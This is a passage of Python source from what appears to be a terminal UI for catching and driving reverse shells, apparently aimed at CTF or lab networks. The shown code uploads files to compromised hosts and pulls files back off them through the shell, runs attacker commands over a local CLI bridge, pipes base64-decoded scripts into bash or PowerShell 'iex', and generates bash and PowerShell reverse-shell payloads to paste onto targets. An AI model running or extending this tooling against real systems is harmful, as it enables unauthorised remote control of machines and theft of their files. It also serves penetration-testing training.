            return self._fail_start(client, "ERR no connected shell")
        if self.xfer is not None or self.capture is not None:
            return self._fail_start(client, "ERR busy: a transfer is already running")
        local = os.path.expanduser(local.strip())
        if not os.path.isfile(local):
            return self._fail_start(client, f"ERR no such local file: {local}")
        base = os.path.basename(local)
        default = (f"C:\\Windows\\Temp\\{base}" if self.kind == "win"
                   else f"/tmp/{base}")
        dest = (dest or "").strip() or default
        token = secrets.token_hex(8)
        tmo = timeout or (self.cli_tmo if client is not None else 300)
        self.cli_tmo = 30
        x = {
            "dir": "ul", "stage": "http", "client": client, "session": sess,
            "token": token, "local": local, "base": base, "dest": dest,
            "stage_path": local, "t0": time.time(), "last": time.time(),
            "got": 0, "total": os.path.getsize(local), "started": False,
            "fallback": False, "fallback_at": 0.0, "grace": 7.0,
            "idle": 45.0, "timeout": tmo, "b64": None,
        }
        self.xfer = x
        if self.start_http():
            self._send_to(sess, self._http_pull_cmd(token, base, dest))
            self.flash(f"HTTP upload: {local} → {dest}")
        else:
            self._schedule_fallback(x, "HTTP server unavailable", delay=0)
        return True

    def _schedule_fallback(self, x, reason, delay=0.35):
        if x is not self.xfer or x.get("stage") != "http" or x.get("fallback"):
            return
        x["fallback"] = True
        x["fallback_at"] = time.time() + delay
        x["fallback_reason"] = reason
        self.flash(f"HTTP failed ({reason}) — falling back to base64")
        sess = x.get("session")
        if delay and sess is not None and sess.alive:
            sess.send(b"\x03")        # interrupt a possibly running client

    def _start_b64(self, x):
        """Initialise and launch the base64-through-the-shell path."""
        tok = x["token"]
        sess = x.get("session")
        if sess is None or not sess.alive:
            self._finish_transfer(False, "ERR shell disconnected before fallback")
            return
        if x.get("dir") == "ul" and os.path.getsize(x["local"]) > 48 * 1024 * 1024:
            self._finish_transfer(
                False, "ERR file too large for the base64 fallback (HTTP failed)")
            return
        x["stage"] = "b64"
        x["b64_started"] = time.time()
        x["t0"] = time.time()          # the fallback gets its own budget
        if x["dir"] == "dl":
            start_prefix = f"__DZI_{tok}__"
            end = f"__DZE_{tok}__"
            remote = x["remote"]
            if self.kind == "win":
                q = remote.replace("'", "''")
                cmd = (f"$p='{q}'; Write-Output ('{start_prefix}' + "
                       f"(Get-Item -LiteralPath $p).Length); "
                       f"$b=[IO.File]::ReadAllBytes($p); "
                       f"for($i=0;$i -lt $b.Length;$i+=57){{"
                       f"[Convert]::ToBase64String($b,$i,[Math]::Min(57,$b.Length-$i))}}; "
                       f"Write-Output '{end}'")
            else:
                q = remote.replace("'", "'\\''")
                cmd = (f"P='{q}'; echo {start_prefix}$(wc -c < \"$P\" 2>/dev/null); "
                       f"(base64 \"$P\" 2>/dev/null || python3 -c "
                       f"'import base64,sys;sys.stdout.write(base64.encodebytes("
                       f"open(sys.argv[1],\"rb\").read()).decode())' \"$P\"); "
                       f"echo {end}")
            self.capture = {
                "kind": "xfer", "state": "wait", "prefix": start_prefix,
                "end": end, "lines": [], "size": None, "t0": time.time(),
                "last": time.time(), "idle": 25.0, "xfer": x, "session": sess,
            }
            self._send_to(sess, cmd)
            self.flash(f"base64 download: {x['remote']}")
            return

        # base64 upload
        local = x["local"]
        raw = open(local, "rb").read()
        b64 = base64.b64encode(raw).decode()
        chunk = 3000
        chunks = [b64[i:i + chunk] for i in range(0, len(b64), chunk)] or [""]
        ack = f"__DZA_{tok}__"
        ok = f"__DZU_{tok}__"
        batch = 6
        cmds = []
        if self.kind == "win":
            tmp = "C:\\Windows\\Temp\\.dz_up_%s.b64" % tok
            dq = x["dest"].replace("'", "''")
            cmds.append(f"Remove-Item -LiteralPath '{tmp}' "
                        f"-ErrorAction SilentlyContinue")
            for i, c in enumerate(chunks):
                cmds.append(f"[IO.File]::AppendAllText('{tmp}','{c}')")
                if (i + 1) % batch == 0:
                    cmds.append(f"Write-Output {ack}")
            cmds.append(f"Write-Output {ack}")
            cmds.append(
                f"[IO.File]::WriteAllBytes('{dq}',[Convert]::FromBase64String("
                f"[IO.File]::ReadAllText('{tmp}'))); "
                f"Remove-Item -LiteralPath '{tmp}' "
                f"-ErrorAction SilentlyContinue; "
                f"(Get-Item -LiteralPath '{dq}').Length; Write-Output {ok}")
        else:
            tmp = "/tmp/.dz_up_%s.b64" % tok
            dq = x["dest"].replace("'", "'\\''")
            # no echo/prompt spam: thousands of chunk commands would otherwise
            # flood the remote pty and our scrollback
            cmds.append("__RS_PS1=$PS1; PS1=; stty -echo 2>/dev/null; true")
            cmds.append(f"rm -f '{tmp}'")
            for i, c in enumerate(chunks):
                cmds.append(f"printf '%s' '{c}' >> '{tmp}'")
                if (i + 1) % batch == 0:
                    cmds.append(f"echo {ack}")
            cmds.append(f"echo {ack}")
            cmds.append(f"base64 -d '{tmp}' > '{dq}' && rm -f '{tmp}' "
                        f"&& wc -c < '{dq}' && echo {ok}; "
                        f"PS1=${{__RS_PS1-$PS1}}; unset __RS_PS1; "
                        f"stty echo 2>/dev/null; true")
        x["b64"] = {
            "dir": "ul", "cmds": cmds, "i": 0, "batch": batch,
            "waiting": False, "ack": ack, "ok": ok, "last_size": None,
            "state": "send", "last": time.time(), "ack_idle": 25.0,
        }
        self.flash(f"base64 upload: {len(raw)} bytes → {x['dest']}")
        self._pump_b64_ul()

    def _capture_line(self, cap, s):
        cap["last"] = time.time()
        if cap.get("kind") == "tab":
            if cap["state"] == "wait":
                if s == cap["start"]:
                    cap["state"] = "collect"
                return
            if s == cap["end"]:
                self.finish_tab()
                return
            cap["lines"].append(s)
            return

        # download capture
        if cap["state"] == "wait":
            if s.startswith(cap["prefix"]):
                digits = s[len(cap["prefix"]):].strip()
                cap["size"] = int(digits) if digits.isdigit() else None
                cap["state"] = "collect"
            return
        if s == cap["end"]:
            cap["state"] = "done"
            self._finish_b64_download(cap)
            return
        cap["lines"].append(s)
        cap["chars"] = cap.get("chars", 0) + len(s)
        if cap["chars"] > 120 * 1024 * 1024:
            self.capture = None
            self._finish_transfer(
                False, "ERR remote file too large (use the HTTP path)")

    def _finish_b64_download(self, cap):
        x = self.xfer
        if x is None or x.get("stage") != "b64" or cap.get("xfer") is not x:
            self.capture = None
            return
        self.capture = None
        if cap.get("size") is None:
            self._finish_transfer(
                False, f"ERR could not stat remote file: {x['remote']}")
            return
        data = re.sub(r"[^A-Za-z0-9+/=]", "", "".join(cap["lines"]))
        try:
            raw = base64.b64decode(data, validate=False)
        except Exception as exc:
            self._finish_transfer(False, f"ERR base64 decode failed: {exc}")
            return
        if len(raw) != cap["size"]:
            self._finish_transfer(
                False, f"ERR size mismatch (got {len(raw)}, "
                       f"target said {cap['size']})")
            return
        try:
            with open(x["out"], "wb") as f:
                f.write(raw)
        except OSError as exc:
            self._finish_transfer(False, f"ERR cannot save: {exc}")
            return
        self._finish_transfer(True, f"saved {len(raw)} bytes -> {x['out']}")

    def _pump_b64_ul(self):
        x = self.xfer
        if x is None or x.get("stage") != "b64" or x["dir"] != "ul":
            return
        b = x.get("b64")
        if not b or b.get("waiting") or b.get("state") == "finish":
            return
        sess = x.get("session")
        if sess is None or not sess.alive:
            return
        sent = 0
        while b["i"] < len(b["cmds"]) and sent < b.get("batch", 6):
            cmd = b["cmds"][b["i"]]
            b["i"] += 1
            sess.send_line(cmd)
            sent += 1
            if cmd == f"echo {b['ack']}" or cmd == f"Write-Output {b['ack']}":
                b["waiting"] = True
                b["last"] = time.time()
                break
        if b["i"] >= len(b["cmds"]):
            b["state"] = "finish"
            b["last"] = time.time()

    def _finish_b64_upload(self, x):
        b = x.get("b64") or {}
        got = b.get("last_size")
        want = x.get("total")
        if got is None:
            self._finish_transfer(False, "ERR upload confirmation missing size")
            return
        if want is not None and got != want:
            self._finish_transfer(
                False, f"ERR size mismatch (remote {got}, local {want})")
            return
        self._finish_transfer(True, f"uploaded {got} bytes -> {x['dest']}")

    def _capture_tick(self):
        cap = self.capture
        if cap is None:
            return
        idle = cap.get("idle", cap.get("timeout", 20))
        if time.time() - cap.get("last", cap["t0"]) <= idle:
            return
        if cap.get("kind") == "tab":
            self.finish_tab()
            return
        self.capture = None
        self._finish_transfer(
            False, f"ERR timed out reading {self.xfer.get('remote', '?')}"
            if self.xfer else "ERR capture timed out")

    def _xfer_tick(self):
        x = self.xfer
        if x is None:
            return
        now = time.time()
        sess = x.get("session")
        if sess is not None and not sess.alive and x.get("stage") == "b64":
            self._finish_transfer(False, "ERR shell disconnected during transfer")
            return
        if now - x["t0"] > x.get("timeout", 300):
            if x.get("stage") == "http":
                self._finish_transfer(False, "ERR timed out waiting for target")
            elif x.get("stage") == "b64":
                self._finish_transfer(False, "ERR transfer timed out")
            return
        if x.get("stage") == "http":
            if x.get("fallback"):
                if now >= x.get("fallback_at", 0):
                    self._start_b64(x)
                return
            if not x.get("started") and now - x["t0"] > x.get("grace", 7):
                self._schedule_fallback(
                    x, f"no HTTP request in {int(x.get('grace', 7))}s")
                return
            if now - x.get("last", x["t0"]) > x.get("idle", 45):
                self._finish_transfer(False, "ERR timed out waiting for target")
            return

        # base64 path
        if x["dir"] == "dl":
            cap = self.capture
            if cap is None:
                self._finish_transfer(False, "ERR download capture lost")
                return
            if now - cap.get("last", cap["t0"]) > cap.get("idle", 25):
                self.capture = None
                self._finish_transfer(
                    False, f"ERR timed out reading {x['remote']}")
            return
        b = x.get("b64") or {}
        if b.get("waiting"):
            if now - b.get("last", x["t0"]) > b.get("ack_idle", 25):
                self._finish_transfer(
                    False, "ERR upload stalled (remote did not acknowledge)")
        elif b.get("state") == "finish":
            if now - b.get("last", x["t0"]) > 30:
                self._finish_transfer(False, "ERR timed out confirming upload")
        else:
            self._pump_b64_ul()

    def _finish_transfer(self, ok, msg):
        x, self.xfer = self.xfer, None
        self.http_stage = None
        if x is not None:
            sess = x.get("session")
            if (x.get("dir") == "ul" and x.get("stage") == "b64"
                    and sess is not None and sess.alive):
                sess.send_line("stty echo 2>/dev/null; true")
            client = x.get("client")
            if client is not None:
                self._cli_send(client, msg + "\n")
                self._cli_drop(client)
        self.flash(msg)
        self._start_next_cli()

    # ---- CLI bridge (unix socket; ./cli talks to this) ----
    def start_bridge(self):
        if self.name:
            probe = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
            probe.settimeout(1)
            try:
                probe.connect(self.bridge)
            except (OSError, socket.timeout):
                pass                    # dead or stale — safe to take over
            else:
                raise OSError(f"instance '{self.name}' already running")
            finally:
                probe.close()
        try:
            os.unlink(self.bridge)
        except FileNotFoundError:
            pass
        srv = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        srv.bind(self.bridge)
        srv.listen(8)
        srv.setblocking(False)
        self.cli_srv = srv
        self.bridge_owned = True

    def _cli_drop(self, client):
        if client in self.cli_clients:
            self.cli_clients.remove(client)
        try:
            client["sock"].close()
        except OSError:
            pass

    def _cli_send(self, client, text):
        """Send a whole reply; a stalled client is dropped, never stalls the TUI."""
        if client not in self.cli_clients:
            return
        data = text.encode()
        sock = client["sock"]
        try:
            sock.setblocking(True)
            sock.settimeout(3.0)
            sock.sendall(data)
        except OSError:
            self._cli_drop(client)
            return
        finally:
            try:
                sock.setblocking(False)
            except OSError:
                pass

    def _cli_accept(self):
        if self.cli_srv is None:
            return
        for _ in range(4):
            try:
                conn, _ = self.cli_srv.accept()
            except (BlockingIOError, InterruptedError):
                return
            except OSError:
                return
            conn.setblocking(False)
            self.cli_clients.append({"sock": conn, "buf": b""})
            self.flash("CLI client connected")

    def _cli_read(self):
        for client in list(self.cli_clients):
            try:
                data = client["sock"].recv(65536)
            except (BlockingIOError, InterruptedError):
                continue
            except OSError:
                self._cli_drop(client)
                continue
            if not data:
                self._cli_drop(client)
                continue
            client["buf"] += data
            if len(client["buf"]) > 65536:      # no newline coming — drop it
                self._cli_drop(client)
                continue
            while b"\n" in client["buf"]:
                line, client["buf"] = client["buf"].split(b"\n", 1)
                text = line.decode(errors="replace").strip()
                if not text:
                    continue
                self._bridge_message(client, text)

    def _bridge_message(self, client, text):
        self._bridge_dispatch(client, text)
        # direct (non-command) bridge verbs must not leak a capture timeout
        # into the next command: @timeout sets it on purpose, @dl/@ul and
        # plain commands consume it (and reset it themselves)
        if (text.startswith("@")
                and not text.startswith(("@dl ", "@ul ", "@timeout "))):
            self.cli_tmo = 30

    def _bridge_dispatch(self, client, text):
        if text.startswith("@timeout "):
            try:
                self.cli_tmo = max(1, min(int(text.split()[1]), 86400))
            except (IndexError, ValueError):
                pass
            return
        if text == "@status" or text == "@sessions":
            self._cli_send(client, self.status_text())
            self._cli_drop(client)
            return
        if text == "@ping":
            self._cli_send(client, "ok\n")
            self._cli_drop(client)
            return
        if text == "@sigint":
            sess = self._shell_for_xfer()
            if sess is None:
                self._cli_send(client, "ERR no connected shell\n")
            else:
                sess.send(b"\x03")
                self._cli_send(client, "ok sigint sent"
                               + (" (pty)\n" if sess.pty else " (no pty)\n"))
            self._cli_drop(client)
            return
        if text == "@stabilize":
            msg = self.bootstrap(self.active, manual=True)
            self._cli_send(client, msg + "\n")
            self._cli_drop(client)
            return
        if text == "@cancel":
            if self.xfer is not None:
                sess = self.xfer.get("session")
                if sess is not None and sess.alive:
                    sess.send(b"\x03")
                self._finish_transfer(False, "ERR cancelled")
                self._cli_send(client, "ok transfer cancelled\n")
            elif self.capture is not None:
                self.capture = None
                self._cli_send(client, "ok capture cancelled\n")
            else:
                self._cli_send(client, "ERR nothing to cancel\n")
            self._cli_drop(client)
            return
        if text == "@cwd":
            self._cli_send(client, f"ok cwd={self.cwd}\n" if self.cwd
                           else "ok cwd (unset)\n")
            self._cli_drop(client)
            return
        if text.startswith("@cwd "):
            path = text[5:].strip()
            # one layer of matching quotes is stripped, so @cwd "" clears
            # (the bridge strips trailing whitespace from every line)
            if len(path) >= 2 and path[0] == path[-1] and path[0] in "'\"":
                path = path[1:-1]
            self.cwd = path
            self._cli_send(client, f"ok cwd={path}\n" if path
                           else "ok cwd cleared\n")
            self._cli_drop(client)
            return
        if text.startswith("@run_b64 ") or text.startswith("@run_async_b64 "):
            # multi-line script as one line (heredoc jam fix): the base64
            # alphabet is shell-safe, the TUI wraps it per target kind
            verb, arg = text.split(None, 1)
            b64 = arg.strip()
            if not re.fullmatch(r"[A-Za-z0-9+/=]+", b64):
                self._cli_send(client, "ERR invalid base64 payload\n")
                self._cli_drop(client)
                return
            cmd = (f"$c=[Text.Encoding]::UTF8.GetString("
                   f"[Convert]::FromBase64String('{b64}')); iex $c"
                   if self.kind == "win"
                   else f"printf '%s' '{b64}' | base64 -d | bash")
            self._cli_cmd(client, cmd, job=verb == "@run_async_b64")
            return
        if text.startswith("@run_async "):
            self._cli_cmd(client, text[len("@run_async "):], job=True)
            return
        if text.startswith("@job "):
            self._cli_send(client, self._job_text(text.split(None, 1)[1].strip()))
            self._cli_drop(client)
            return
        if text.startswith("@dl ") or text.startswith("@ul "):
            verb, arg = text.split(None, 1)
            arg = arg.strip()
            if not arg:
                self._cli_send(client, f"ERR usage: {verb} <path>\n")
                self._cli_drop(client)
                return
            timeout = self.cli_tmo
            if verb == "@dl":
                self.begin_download(arg, client=client, timeout=timeout)
            else:
                self.begin_upload(arg, client=client, timeout=timeout)
            return
        self._cli_cmd(client, text)

    def _xfer_status(self):
        """In-progress transfer detail for status (thoughts item 10)."""
        x = self.xfer
        if x is None:
            return "-"
        total = x.get("total")
        el = int(time.time() - x.get("t0", time.time()))
        return (f"{x.get('dir', '?')}/{x.get('stage', '?')} "
                f"{x.get('got', 0)}/{total if total is not None else '?'}B {el}s")

    def status_text(self):
        a = self.active
        alive = [s for s in self.sessions if s.alive]
        kv = {
            "instance": self.name or "default",
            "kind": self.kind or "-",
            "port": self.port or "-",
            "stable_port": self.stable_port or "-",
            "http_port": self.http_port or "-",
            "connected": int(bool(a and a.alive)),
            "sessions": len(alive),
            "active": a.id if a else 0,
            "stable": int(bool(a and a.stable)),
            "pty": int(bool(a and a.pty)),
            "auto_stable": int(self.auto_stable),
            "transfer": self._xfer_status(),
            "cwd": self.cwd or "-",
        }
        lines = [" ".join(f"{k}={v}" for k, v in kv.items())]
        for s in self.sessions:
            lines.append(
                f"session id={s.id} addr={s.addr[0] if s.addr else '?'}:"
                f"{s.addr[1] if s.addr else '?'} primary={int(s.primary)} "
                f"alive={int(s.alive)} stable={int(s.stable)} pty={int(s.pty)} "
                f"boot={int(s.bootstrapped)} active={int(s is self.active)}")
        return "\n".join(lines) + "\n"

    def _cli_cmd(self, client, cmd, job=False):
        sess = self._shell_for_xfer()
        if sess is None:
            self._cli_send(client, "ERR no connected shell\n")
            self._cli_drop(client)
            return
        if self.xfer is not None or self.capture is not None:
            self._cli_send(client, "ERR busy: a file transfer is running "
                                   "(retry or use @cancel)\n")
            self._cli_drop(client)
            return
        jid = self._job_new(cmd) if job else 0
        if self.cli_run is not None:
            if len(self.cli_queue) >= 8:
                if jid:
                    self._jobs.pop(jid, None)
                self._cli_send(client, "ERR busy: CLI queue full\n")
                self._cli_drop(client)
                return
            self.cli_queue.append({"client": client, "cmd": cmd,
                                   "timeout": self.cli_tmo, "job": jid})
            self.cli_tmo = 30
            self.flash(f"CLI command queued ({len(self.cli_queue)})")
            if jid:
                self._cli_send(client,
                               f"ok job={jid} queued={len(self.cli_queue)}\n")
                self._cli_drop(client)
            return
        self._cli_start_run(client, cmd, self.cli_tmo, job=jid)
        if jid:
            # answer the job request now; the run's output lands in the job
            # record when it finishes (its client is already gone)
            self._cli_send(client, f"ok job={jid}\n")
            self._cli_drop(client)

    def _job_new(self, cmd):
        self._job_seq += 1
        jid = self._job_seq
        # starts "queued"; _cli_start_run flips it to "running" when the run
        # actually begins (a job can wait behind a slower one in the queue)
        self.jobs[jid] = {"id": jid, "cmd": cmd, "t0": time.time(),
                          "status": "queued", "output": None}
        while len(self.jobs) > 50:          # keep the record count bounded
            del self.jobs[next(iter(self.jobs))]
        return jid

    def _job_text(self, jid):
        try:
            job = self.jobs[int(jid)]
        except (KeyError, TypeError, ValueError):
            return f"ERR not a job id: {jid}\n"
        if job["status"] in ("queued", "running"):
            return (f"job={job['id']} status={job['status']} "
                    f"elapsed={int(time.time() - job['t0'])}s\n")
        out = job["output"] or ""
        tail = "\n" if out and not out.endswith("\n") else ""
        return (f"job={job['id']} status={job['status']}\n"
                f"--- output ---\n{out}{tail}")

    def _cli_start_run(self, client, cmd, timeout, job=0):
        cmd_orig = cmd
        tok = secrets.token_hex(5)
        start = f"__CLISTART_{tok}__"
        end = f"__CLIEND_{tok}__"
        # marker-collision caveat (thoughts item 8): a command that echoes the
        # marker itself (e.g. grepping for __CLISTART_) could confuse capture;
        # the random token makes this negligible in practice
        if self.cwd:
            if self.kind == "win":
                q = self.cwd.replace("'", "''")
                cmd = f"Set-Location -LiteralPath '{q}'; " + cmd
            else:
                q = self.cwd.replace("'", "'\\''")
                cmd = f"cd -- '{q}'; " + cmd
        if job and job in self.jobs:
            self.jobs[job]["status"] = "running"   # queued -> running
        self.cli_run = {"client": client, "cmd": cmd, "start": start, "end": end,
                        "collecting": False, "lines": [],
                        "t0": time.time(), "timeout": timeout,
                        "session": self.active, "job": job}
        self.cli_tmo = 30
        # START marker first: any stale END from a command that timed out is
        # discarded before collection begins, so output can never be attributed
        # to the wrong command.
        self._send_to(self.active, f"echo {start}; {cmd}; echo {end}")
        self.history.append(cmd_orig)   # history shows the bare command
        self.flash(f"CLI: {cmd[:60]}")

    def _start_next_cli(self):
        if self.cli_run is not None or self.xfer is not None:
            return
        while self.cli_queue:
            item = self.cli_queue.popleft()
            # run even if the requesting client is gone: async jobs must
            # still execute (their output lands in the job record), and
            # _cli_send already no-ops on dropped clients
            if self._shell_for_xfer() is not None:
                self._cli_start_run(item["client"], item["cmd"],
                                    item["timeout"], job=item.get("job", 0))
                return

    def _cli_flush(self, note=None):
        run, self.cli_run = self.cli_run, None
        if run is None:
            return
        lines = run["lines"]
        text = "\n".join(lines)
        if note:
            text += ("\n" if text else "") + note
        job = self.jobs.get(run.get("job"))
        if job is not None:
            note = note or ""
            job["status"] = ("timeout" if "timed out" in note
                             else "disconnected" if "disconnected" in note
                             else "done")
            job["output"] = text
        self._cli_send(run["client"], text + ("\n" if text else ""))
        self._cli_drop(run["client"])
        self._start_next_cli()

    def _cli_timeout(self):
        run = self.cli_run
        if run is not None and time.time() - run["t0"] > run["timeout"]:
            self._cli_flush(f"(timed out after {run['timeout']}s — "
                            f"showing partial output)")

    # ---- payloads ----
    def make_payload(self, kind, port):
        tmpl = BASH_PAYLOAD if kind == "linux" else PS_PAYLOAD
        self.payload = tmpl.replace("__IP__", self.ip).replace("__PORT__", str(port))
        os.makedirs(PAYLOADS, exist_ok=True)
        name = "linux-bash-shell" if kind == "linux" else "win-ps-shell"
        self.path = os.path.join(PAYLOADS, f"{name}-{port}.txt")
        with open(self.path, "w") as f:
            f.write(self.payload + "\n")

    def select(self, kind, port=None):
        port = port if port else fresh_port()
        self.kind = kind
        if self.xfer is not None:
            self._finish_transfer(False, "ERR cancelled: payload changed")
        self.make_payload(kind, port)
        up = self.start_listener(port)
        self.mode = "control"
        self.scroll = 0
        if up:
            self.flash(f"{kind} payload on :{port} (stable :{self.stable_port}) "
                       "— waiting for connection")
        else:
            self.flash(f"{kind} payload: listener failed on :{port}")

    def prompt_port(self):
        h, w = self.std.getmaxyx()
        self.std.nodelay(False)
        curses.echo()
        self.std.move(h - 2, 1)
        self.std.clrtoeol()
        self.std.addstr(f"new port (current {self.port}): ")
        self.std.refresh()
        try:
            raw = self.std.getstr(h - 1, 0, 10).decode().strip()
        except curses.error:
            raw = ""
        curses.noecho()
        self.std.nodelay(True)
        self.std.move(h - 2, 0)
        self.std.clrtoeol()
        self.std.move(h - 1, 0)
        self.std.clrtoeol()
        if not raw:
            return
        if not raw.isdigit() or not port_free(int(raw)):
            self.flash(f"port {raw} invalid or busy")
            return
        open(STATE, "w").write(raw)
        self.select(self.kind or "linux", int(raw))

    def copy_clip(self):
        if not self.payload:
            self.flash("no payload yet — Ctrl+L or Ctrl+W first")
            return
        for cmd in (["xclip", "-selection", "clipboard"],
                    ["wl-copy"], ["xsel", "-b", "-i"]):
            if shutil.which(cmd[0]):
                try:
                    subprocess.run(cmd, input=self.payload, text=True, check=True)
                    self.flash(f"payload copied to clipboard ({cmd[0]})")
                    return
                except subprocess.CalledProcessError:
                    pass
        self.flash("no clipboard tool found (xclip/wl-copy/xsel)")

    def prompt(self, label):
        h, w = self.std.getmaxyx()
        self.std.nodelay(False)
        curses.echo()
        self.std.move(h - 2, 1)
        self.std.clrtoeol()
        self.std.addstr(f"{label}: ")
        self.std.refresh()
        try:
            raw = self.std.getstr(h - 1, 0, 300).decode(errors="replace").strip()
        except curses.error:
            raw = ""
        curses.noecho()
        self.std.nodelay(True)
        self.std.move(h - 2, 0)
        self.std.clrtoeol()
        self.std.move(h - 1, 0)
        self.std.clrtoeol()
        return raw

    def prompt_download(self):
        if self.xfer is not None:
            self.flash("a transfer is already running")
            return
        path = self.prompt("download remote file")
        if path:
            self.begin_download(path)

    def prompt_upload(self):
        if self.xfer is not None:
            self.flash("a transfer is already running")
            return
        local = self.prompt("upload local file")
        if not local:
            return
        local = os.path.expanduser(local)
        if not os.path.isfile(local):
            self.flash(f"no such file: {local}")
            return
        default = (f"C:\\Windows\\Temp\\{os.path.basename(local)}"
                   if self.kind == "win" else f"/tmp/{os.path.basename(local)}")
        dest = self.prompt(f"remote path (default {default})") or default
        self.begin_upload(local, dest=dest)

    def flash(self, text):
        self.msg = text
        self.msg_until = time.time() + 6

    def xfer_ready(self):
        if self._shell_for_xfer() is None:
            self.flash("no connected shell — Ctrl+L/Ctrl+W first, wait for connect")
            return False
        return True

    # ---- local input line ----
    def send(self, data):
        if self.active is not None and self.active.alive:
            self.active.send(data)
            self.scroll = 0
            return True
        return False

    def submit_line(self):
        line = self.line
        if self.active is not None and self.active.alive:
            self.active.send_line(line)
            self.scroll = 0
        if line.strip():
            self.history.append(line)
        self.line = ""
        self.cpos = 0
        self.hist_idx = None
        self._tab_state = None

    def hist_prev(self):
        if not self.history:
            return
        if self.hist_idx is None:
            self.hist_idx = len(self.history) - 1
        elif self.hist_idx > 0:
            self.hist_idx -= 1
        self.line = self.history[self.hist_idx]
        self.cpos = len(self.line)

    def hist_next(self):
        if self.hist_idx is None:
            return
        self.hist_idx += 1
        if self.hist_idx >= len(self.history):
            self.hist_idx = None
            self.line = ""
        else:
            self.line = self.history[self.hist_idx]
        self.cpos = len(self.line)

    def delete_word(self):
        if self.cpos <= 0:
            return
        i = self.cpos
        while i > 0 and self.line[i - 1] == " ":
            i -= 1
        while i > 0 and self.line[i - 1] != " ":
            i -= 1
        self.line = self.line[:i] + self.line[self.cpos:]
        self.cpos = i

    def tab_complete(self):
        cur = self.line
        st = getattr(self, "_tab_state", None)
        if st and cur.startswith(st[0]) and cur == st[1][st[2]]:
            base, cands, idx = st
            idx = (idx + 1) % len(cands)
        else:
            base = cur
            cands = sorted({h for h in self.history if h.startswith(cur)})
            if not cands:
                return
            idx = 0
        self.line = cands[idx]
        self._tab_state = (base, cands, idx)
        self.cpos = len(self.line)

    def tab_key(self):
        if (self.active is None or not self.active.alive or self.capture is not None
                or self.xfer is not None or self.cli_run is not None):
            self.tab_complete()
            return
        m = re.search(r"(\S*)$", self.line)
        token = m.group(1) if m else ""
        if not token or self.kind != "linux":
            self.tab_complete()
            return
        self._tab = {"token": token}
        self.capture = {"start": "__DZS__", "end": "__DZE__", "lines": [],
                        "state": "wait", "kind": "tab", "t0": time.time(),
                        "last": time.time(), "idle": 5.0, "timeout": 5,
                        "session": self.active}
        tok = token.replace("'", "'\\''")
        self._send_to(self.active,
                      f"echo __DZS__; compgen -f -- '{tok}'; echo __DZE__")

    def finish_tab(self):
        cap, self.capture = self.capture, None
        if cap is None:
            return
        tok = (self._tab or {}).get("token", "")
        self._tab = None
        if not tok:
            return
        cands = [l.strip() for l in cap["lines"] if l.strip()]
        if not cands:
            self.tab_complete()
            return
        pref = os.path.commonprefix(cands)
        m = re.search(r"(\S*)$", self.line)
        if not m or m.group(1) != tok:
            return
        if len(pref) > len(tok):
            self.line = self.line[:m.start(1)] + pref
            self.cpos = len(self.line)
        self._tab_state = None

    def _draw_input(self, h, w):
        row = h - 4
        prefix = "» "
        tw = max(w - 4, 8)
        start = max(0, self.cpos - tw + 1)
        seg = self.line[start:start + tw]
        self._put(row, 1, prefix, "dim")
        self._put(row, 1 + len(prefix), seg)
        ccol = 1 + len(prefix) + self.cpos - start
        if ccol < w - 1:
            ch = self.line[self.cpos] if self.cpos < len(self.line) else " "
            try:
                self.std.addch(row, ccol, ch, curses.A_REVERSE)
            except curses.error:
                pass

    # ---- drawing ----
    def _sig(self):
        """Cheap signature of everything draw() renders.

        The loop only redraws when this changes. Repainting every 30 ms even
        when nothing happens makes terminals drop the mouse text selection,
        which is why selecting output in the pane used to break.
        """
        a = self.active
        h, w = self.std.getmaxyx()
        return (
            h, w, self.mode, self.scroll_mode, self.scroll, self.avail,
            self.name, self.ip, self.iface, self.kind, self.port,
            self.stable_port, self.http_port, self.auto_stable,
            self._transfer_tag(), self.payload,
            (a.id, a.alive, a.stable, a.pty, len(a.out), a.pending) if a else None,
            sum(1 for s in self.sessions if s.alive),
            self.line, self.cpos,
            self.msg if time.time() < self.msg_until else "",
        )

    def _transfer_tag(self):
        x = self.xfer
        if not x:
            return ""
        arrow = "↓" if x["dir"] == "dl" else "↑"
        if x.get("stage") == "http":
            if x.get("total"):
                pct = min(99, int(100 * x.get("got", 0) / x["total"]))
                return f" HTTP{arrow}{pct}%"
            if x.get("started"):
                return f" HTTP{arrow}"
            return f" HTTP{arrow}…"
        return f" b64{arrow}"

    def draw(self):
        self.std.erase()
        h, w = self.std.getmaxyx()

        title = f" revshell TUI {('[' + self.name + ']') if self.name else ''} "
        if self.mode == "shell" and self.scroll_mode:
            chip = " SCROLL MODE "
        elif self.mode == "shell":
            chip = " SHELL MODE "
        else:
            chip = " CONTROL MODE "
        chip_attr = self.attr("shell" if self.mode == "shell" else "ctrl")
        self.std.addstr(0, 0, title.ljust(w - 1), curses.A_REVERSE)
        if w > len(title) + len(chip) + 1:
            self.std.addstr(0, len(title), chip, chip_attr | curses.A_BOLD)

        row = 2
        tunnel = self.iface.startswith(("tun", "tap", "wg"))
        ipinfo = (f"IP: {self.ip} ({self.iface})" if tunnel else
                  f"IP: {self.ip} ({self.iface}) — NO TUNNEL! connect OpenVPN for tun0")
        self._put(row, 1, ipinfo, "ok" if tunnel else "bad", bold=True)
        row += 1

        if self.port:
            col = self._put(row, 1, " linux bash " if self.kind == "linux"
                            else " windows ps ", bold=True)
            col = self._put(row, col, f":{self.port}")
            if self.stable_port:
                col = self._put(row, col, f" → :{self.stable_port}", "dim")
            a = self.active
            alive = [s for s in self.sessions if s.alive]
            if a is not None and a.alive:
                state = "● CONNECTED"
                col = self._put(row, col + 2, state, "ok", bold=True)
                tag = f" #{a.id} {a.state}"
                if a.stable:
                    tag += "·pty" if a.pty else "·no-pty"
                if len(alive) > 1:
                    tag += f" [{len(alive)}]"
                col = self._put(row, col, tag, "info")
            else:
                col = self._put(row, col + 2, "○ waiting", "warn", bold=True)
            if self.http_srv is not None:
                self._put(row, col + 2, f"HTTP :{self.http_port}", "info")
                self._put(row, col + 2 + len(f"HTTP :{self.http_port}"),
                          self._transfer_tag(), "info")
            if not self.auto_stable:
                self._put(row, w - 10, "STAB OFF", "bad")
        else:
            self._put(row, 1, "no listener — Ctrl+L (linux) / Ctrl+W (win)", "warn")
        row += 1
        self.std.addnstr(row, 0, "─" * (w - 1), w - 1, curses.A_DIM)
        row += 1

        lines = self.active.out if self.active is not None else deque()
        pending = self.active.pending if self.active is not None else ""

        if self.mode == "shell":
            avail = max(h - row - 5, 1)
            self.avail = avail
            all_lines = list(lines)
